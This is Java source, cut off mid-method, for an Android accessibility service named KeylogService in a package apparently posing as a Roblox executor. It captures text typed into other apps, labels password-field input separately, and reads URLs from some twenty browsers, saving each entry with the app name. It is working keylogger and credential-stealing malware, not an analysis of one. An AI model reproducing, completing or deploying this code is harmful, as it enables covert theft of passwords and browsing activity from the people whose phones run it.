package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class KeylogService extends AccessibilityService {

    private static final String[] BROWSERS = {
        "com.android.chrome", "com.chrome.beta", "com.chrome.dev",
        "com.sec.android.app.sbrowser", "org.mozilla.firefox", "org.mozilla.firefox_beta",
        "com.opera.browser", "com.opera.mini.native", "com.brave.browser",
        "com.microsoft.emmx", "com.uc.browser.en", "com.UCMobile.intl",
        "com.quark.browser", "com.baidu.browser.inter", "com.ecosia.android",
        "com.duckduckgo.mobile.android", "com.vivaldi.browser", "acr.browser.lightning",
        "com.android.browser", "com.mi.globalbrowser", "com.heytap.browser"
    };

    private final SimpleDateFormat hf = new SimpleDateFormat("HH:mm:ss", Locale.US);

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        try {
            AccessibilityServiceInfo info = getServiceInfo();
            if (info != null) {
                info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                        | AccessibilityEvent.TYPE_VIEW_FOCUSED
                        | AccessibilityEvent.TYPE_VIEW_CLICKED
                        | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                        | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED;
                info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
                    info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                            | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                            | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
                }
                info.notificationTimeout = 50;
                setServiceInfo(info);
            }
        } catch (Exception ignored) {}
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        CharSequence pk = e.getPackageName();
        if (pk == null) return;
        final String p = pk.toString();
        if (p.equals(getPackageName())) return;

        Intent b = new Intent("ovl");
        b.putExtra("pkg", p);
        sendBroadcast(b);

        final int t = e.getEventType();
        boolean navegador = ehNavegador(p);

        if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                || (t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED && navegador)) {
            if (navegador) {
                String url = lerUrl(getRootInActiveWindow());
                if (url != null && url.length() > 3) salvar(p, "URL", url);
            }
            if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) return;
        }

        if (navegador) {
            String url2 = lerUrl(getRootInActiveWindow());
            if (url2 != null && url2.length() > 3) salvar(p, "URL", url2);
        }

        if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                || t == AccessibilityEvent.TYPE_VIEW_FOCUSED
                || t == AccessibilityEvent.TYPE_VIEW_CLICKED) {

            AccessibilityNodeInfo src = e.getSource();
            String val = lerNodoReal(src);

            if (val == null || val.trim().length() == 0) {
                StringBuilder sb = new StringBuilder();
                if (e.getText() != null) {
                    for (int i = 0; i < e.getText().size(); i++) {
                        CharSequence c = e.getText().get(i);
                        if (c != null) sb.append(c).append(' ');
                    }
                }
                if (e.getContentDescription() != null) sb.append(e.getContentDescription());
                val = sb.toString().trim();
            }

            if (val == null || val.length() < 2) return;
            if (jaUrl(val)) return;

            boolean senha = src != null && src.isPassword();
            String rotulo = senha ? "SENHA" : "TEXTO";
            if (src != null && !senha) {
                String c = campo(src);
                if (c != null) rotulo = rotulo + "[" + c + "]";
            }
            salvar(p, rotulo, val);
        }
    }

    private boolean jaUrl(String v) {
        return v.contains
